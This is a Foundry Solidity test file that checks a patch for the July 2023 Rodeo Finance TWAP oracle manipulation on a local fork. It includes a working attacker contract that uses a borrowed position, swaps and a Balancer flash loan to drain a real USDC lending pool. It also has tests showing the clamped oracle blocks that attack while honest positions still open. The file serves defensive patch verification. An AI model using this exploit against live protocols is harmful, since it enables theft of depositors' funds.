// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Rodeo Finance (Jul 2023) OracleTWAP manipulation.
//
// The fix (patch/fix.diff): OracleTWAP.update() clamps each new sample to within 5% of
// the previous one, and OracleTWAP.latestAnswer() checks each of its 4 samples against
// their average and reverts with "price deviation" when any sample is more than 10% away. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-07-RodeoFinance_exp --match-path test/RodeoFinance_patch.sol -vv

interface IRodeoERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRodeoInvestor {
    function earn(address usr, address pol, uint256 str, uint256 amt, uint256 bor, bytes memory dat)
        external
        returns (uint256);
    function positions(uint256 id)
        external
        view
        returns (address owner, address pool, uint256 strategy, uint256 outset, uint256 amount, uint256 shares, uint256 borrow);
    function life(uint256 id) external view returns (uint256);
}

interface IRodeoOracle {
    function latestAnswer() external view returns (int256);
    function prices(uint256) external view returns (int256);
    function update() external;
}

/// Stand-in for the underlying spot oracle (OracleUniswapV2Eth), which is not in the fork state.
contract MockSpotOracle {
    int256 public latestAnswer;

    function set(int256 p) external {
        latestAnswer = p;
    }

    function decimals() external pure returns (uint8) {
        return 18;
    }
}

interface ICamelotPairReserves {
    function token0() external view returns (address);
}

interface IRodeoCamelotRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        address to,
        address referrer,
        uint256 deadline
    ) external;
}

interface IRodeoSwapRouter {
    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }

    function exactInput(ExactInputParams memory params) external payable returns (uint256 amountOut);
}

interface IRodeoBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

IRodeoERC20 constant UNSHETH = IRodeoERC20(0x0Ae38f7E10A43B5b2fB064B42a2f4514cbA909ef);
IRodeoERC20 constant WETH = IRodeoERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
IRodeoERC20 constant USDC = IRodeoERC20(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
IRodeoInvestor constant INVESTOR = IRodeoInvestor(0x8accf43Dd31DfCd4919cc7d65912A475BfA60369);
IRodeoOracle constant TWAP = IRodeoOracle(0xf3721d8A2c051643e06BF2646762522FA66100dA);
address constant USDC_POOL = 0x0032F5E1520a66C6E572e96A11fBF54aea26f9bE;
address constant UNSHETH_WETH_PAIR = 0x29fC01f04032c76cA40f353c7dF685f4444c15eD;
address constant USDC_WETH_PAIR = 0x84652bb2539513BAf36e225c930Fdd8eaa63CE27;

/// The DeFiHackLabs attack from test/RodeoFinance_exp.sol (run inline there), moved into
/// its own contract so it can run against both versions.
contract RodeoAttacker {
    IRodeoCamelotRouter constant Router = IRodeoCamelotRouter(0xc873fEcbd354f5A56E00E710B90EF4201db2448d);
    IRodeoSwapRouter constant SwapRouter = IRodeoSwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    IRodeoBalancerVault constant Vault = IRodeoBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

    function run() external {
        UNSHETH.approve(address(Router), type(uint256).max);
        WETH.approve(address(Router), type(uint256).max);
        USDC.approve(address(SwapRouter), type(uint256).max);

        INVESTOR.earn(address(this), USDC_POOL, 41, 0, 400_000 * 1e6, abi.encode(500));
        swapTokens(UNSHETH.balanceOf(address(this)), address(UNSHETH), address(WETH));
        swapTokens(WETH.balanceOf(address(this)), address(WETH), address(USDC));
        swapUSDCToWETH();

        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 30e18;
        Vault.flashLoan(address(this), tokens, amounts, bytes(""));
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory, bytes memory) external {
        swapTokens(amounts[0], address(WETH), address(USDC));
        swapUSDCToWETH();
        WETH.transfer(address(Vault), amounts[0]);
    }

    function swapTokens(uint256 amountIn, address fromToken, address toToken) internal {
        address[] memory path = new address[](2);
        path[0] = fromToken;
        path[1] = toToken;
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountIn, 0, path, address(this), address(0), block.timestamp + 100
        );
    }

    function swapUSDCToWETH() internal {
        bytes memory path = abi.encodePacked(address(USDC), uint24(500), address(WETH));
        IRodeoSwapRouter.ExactInputParams memory params = IRodeoSwapRouter.ExactInputParams(
            path, address(this), block.timestamp + 100, USDC.balanceOf(address(this)), 0
        );
        SwapRouter.exactInput(params);
    }
}

contract RodeoFinancePatchTest is Test {
    uint256 constant STASH = 47_294_222_088_336_002_957; // the attacker's pre-acquired unshETH
    string constant PATCHED_RUNTIME = "patch/runtime/0xf3721d8a2c051643e06bf2646762522fa66100da.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 110_043_452);
        vm.label(address(TWAP), "OracleTWAP");
        vm.label(address(INVESTOR), "Investor");
        vm.label(USDC_POOL, "USDC Pool");
    }

    function _applyPatch() internal {
        vm.etch(address(TWAP), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (RodeoAttacker attacker) {
        attacker = new RodeoAttacker{salt: bytes32(uint256(0x40de0))}();
        deal(address(UNSHETH), address(attacker), STASH);
    }

    function _reserves(address pair) internal view returns (uint256 r0, uint256 r1) {
        (bool ok, bytes memory ret) = pair.staticcall(abi.encodeWithSignature("getReserves()"));
        require(ok, "getReserves");
        (r0, r1) = abi.decode(ret, (uint256, uint256));
    }

    /// unshETH spot price in USD (18 decimals) from the two Camelot pairs at the fork block:
    /// unshETH/WETH reserves x WETH/USDC reserves. Used only to build honest TWAP samples.
    function _spotUsd() internal view returns (uint256) {
        (uint256 a0, uint256 a1) = _reserves(UNSHETH_WETH_PAIR);
        (uint256 wethPerUnsh, uint256 unsh) =
            ICamelotPairReserves(UNSHETH_WETH_PAIR).token0() == address(UNSHETH) ? (a1, a0) : (a0, a1);
        (uint256 b0, uint256 b1) = _reserves(USDC_WETH_PAIR);
        (uint256 usdc, uint256 weth) = ICamelotPairReserves(USDC_WETH_PAIR).token0() == address(USDC) ? (b0, b1) : (b1, b0);
        uint256 ethUsd = usdc * 1e12 * 1e18 / weth; // USDC has 6 decimals
        return wethPerUnsh * ethUsd / unsh;
    }

    /// Store four TWAP samples (prices[0..3] live in slots 1..4 of OracleTWAP).
    function _setSamples(int256 p0, int256 p1, int256 p2, int256 p3) internal {
        vm.store(address(TWAP), bytes32(uint256(1)), bytes32(uint256(p0)));
        vm.store(address(TWAP), bytes32(uint256(2)), bytes32(uint256(p1)));
        vm.store(address(TWAP), bytes32(uint256(3)), bytes32(uint256(p2)));
        vm.store(address(TWAP), bytes32(uint256(4)), bytes32(uint256(p3)));
    }

    /// Control: the unpatched oracle returns the poisoned average and the pool is drained.
    function test_vulnerable_poisonedTwapDrainsPool() public {
        uint256 poolBefore = USDC.balanceOf(USDC_POOL);
        emit log_named_decimal_int("vulnerable: TWAP price (USD/unshETH)", TWAP.latestAnswer(), 18);
        RodeoAttacker attacker = _newAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pool USDC lent out", poolBefore - USDC.balanceOf(USDC_POOL), 6);
        assertGt(WETH.balanceOf(address(attacker)), 144 ether, "attack should net > 144 WETH");
        assertEq(poolBefore - USDC.balanceOf(USDC_POOL), 400_000e6, "pool lends 400,000 USDC");
    }

    /// The patched oracle: the same attack reverts and the pool keeps its USDC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = USDC.balanceOf(USDC_POOL);
        RodeoAttacker attacker = _newAttacker();
        emit log_named_decimal_int("patched: sample prices[0]", TWAP.prices(0), 18);
        emit log_named_decimal_int("patched: sample prices[2]", TWAP.prices(2), 18);

        vm.expectRevert(bytes("price deviation"));
        TWAP.latestAnswer();

        vm.expectRevert(bytes("price deviation"));
        attacker.run();

        emit log_named_decimal_uint("patched: pool USDC", USDC.balanceOf(USDC_POOL), 6);
        assertEq(USDC.balanceOf(USDC_POOL), poolBefore, "pool keeps its USDC");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(UNSHETH.balanceOf(address(attacker)), STASH, "stash untouched");
    }

    /// The patch keeps the oracle working: samples that agree within 10% are averaged as before,
    /// and one sample outside the band (the start of a poisoning) is refused.
    function test_patched_agreeingSamplesStillPriced() public {
        _applyPatch();
        int256 spot = int256(_spotUsd());
        emit log_named_decimal_int("unshETH spot from the Camelot pairs (USD)", spot, 18);

        // Honest drift over two hours: -2%, -1%, +1%, +2% around the spot.
        _setSamples(spot * 98 / 100, spot * 99 / 100, spot * 101 / 100, spot * 102 / 100);
        int256 expected = (spot * 98 / 100 + spot * 99 / 100 + spot * 101 / 100 + spot * 102 / 100) / 4;
        assertEq(TWAP.latestAnswer(), expected, "mean of agreeing samples");

        // One sample 20% above the others: its distance from the average (~15%) exceeds the band.
        _setSamples(spot, spot, spot, spot * 120 / 100);
        vm.expectRevert(bytes("price deviation"));
        TWAP.latestAnswer();
    }

    /// With an honest TWAP the patched oracle still lets a user open a leveraged position.
    function test_patched_honestLeveragedPositionOpens() public {
        _applyPatch();
        int256 spot = int256(_spotUsd());
        _setSamples(spot, spot * 101 / 100, spot * 99 / 100, spot);

        address alice = makeAddr("alice");
        deal(address(USDC), alice, 1_000e6);
        vm.startPrank(alice);
        USDC.approve(address(INVESTOR), type(uint256).max);
        uint256 poolBefore = USDC.balanceOf(USDC_POOL);
        uint256 id = INVESTOR.earn(alice, USDC_POOL, 41, 1_000e6, 1_000e6, abi.encode(500));
        vm.stopPrank();

        (address owner,,,,, uint256 shares, uint256 borrow) = INVESTOR.positions(id);
        uint256 life = INVESTOR.life(id);
        emit log_named_uint("position id", id);
        emit log_named_decimal_uint("position health (life)", life, 18);
        emit log_named_decimal_uint("pool USDC lent", poolBefore - USDC.balanceOf(USDC_POOL), 6);
        assertEq(owner, alice);
        assertGt(shares, 0, "strategy shares minted");
        assertGt(borrow, 0, "borrow recorded");
        assertGe(life, 1e18, "position healthy");
        assertEq(poolBefore - USDC.balanceOf(USDC_POOL), 1_000e6, "pool lent 1,000 USDC");
    }

    /// Point OracleTWAP at a mock spot oracle (slot 0), authorise this test as keeper
    /// (exec mapping, slot 7) and start from 4 honest samples at the spot.
    function _keeperSetup(int256 spot) internal returns (MockSpotOracle spotOracle) {
        spotOracle = new MockSpotOracle{salt: bytes32(uint256(0x5907))}();
        vm.store(address(TWAP), bytes32(uint256(0)), bytes32(uint256(uint160(address(spotOracle)))));
        vm.store(address(TWAP), keccak256(abi.encode(address(this), uint256(7))), bytes32(uint256(1)));
        _setSamples(spot, spot, spot, spot);
    }

    /// Sandwich 4 consecutive updates: the spot oracle reads `pumped` at every update.
    function _pumpFourUpdates(MockSpotOracle spotOracle, int256 pumped) internal returns (int256) {
        spotOracle.set(pumped);
        for (uint256 i = 0; i < 4; i++) {
            vm.warp(block.timestamp + 31 minutes);
            TWAP.update();
        }
        return TWAP.latestAnswer();
    }

    /// The write path: an attacker who pumps the pool at all 4 consecutive updates (one more than
    /// the real attack) fills the original TWAP with the pumped price; the patched update()
    /// moves each sample at most 5%, so the average rises by about 13% instead of 60%.
    function test_patched_sustainedPumpClampedPerUpdate() public {
        int256 spot = int256(_spotUsd());
        int256 pumped = spot * 160 / 100;
        uint256 snap = vm.snapshotState();

        MockSpotOracle spotOracle = _keeperSetup(spot);
        int256 vulnerable = _pumpFourUpdates(spotOracle, pumped);
        emit log_named_decimal_int("original update(): TWAP after 4 pumped updates", vulnerable, 18);
        assertEq(vulnerable, pumped, "original TWAP takes the pumped price");

        vm.revertToState(snap);
        _applyPatch();
        spotOracle = _keeperSetup(spot);
        int256 patched = _pumpFourUpdates(spotOracle, pumped);
        emit log_named_decimal_int("patched update(): TWAP after 4 pumped updates", patched, 18);
        int256 expected = (spot * 105 / 100 + spot * 11025 / 10000 + spot * 1157625 / 1000000
            + spot * 121550625 / 100000000) / 4;
        assertApproxEqRel(patched, expected, 1e12, "each sample steps 5% from the previous one");
        assertLt(patched, spot * 114 / 100, "average up at most ~13%");

        // An honest move inside the step is recorded exactly.
        int256 last = TWAP.prices(uint256(vm.load(address(TWAP), bytes32(uint256(5)))));
        spotOracle.set(last * 103 / 100);
        vm.warp(block.timestamp + 31 minutes);
        TWAP.update();
        assertEq(TWAP.prices(uint256(vm.load(address(TWAP), bytes32(uint256(5))))), last * 103 / 100, "honest +3% sample unclamped");
    }
}
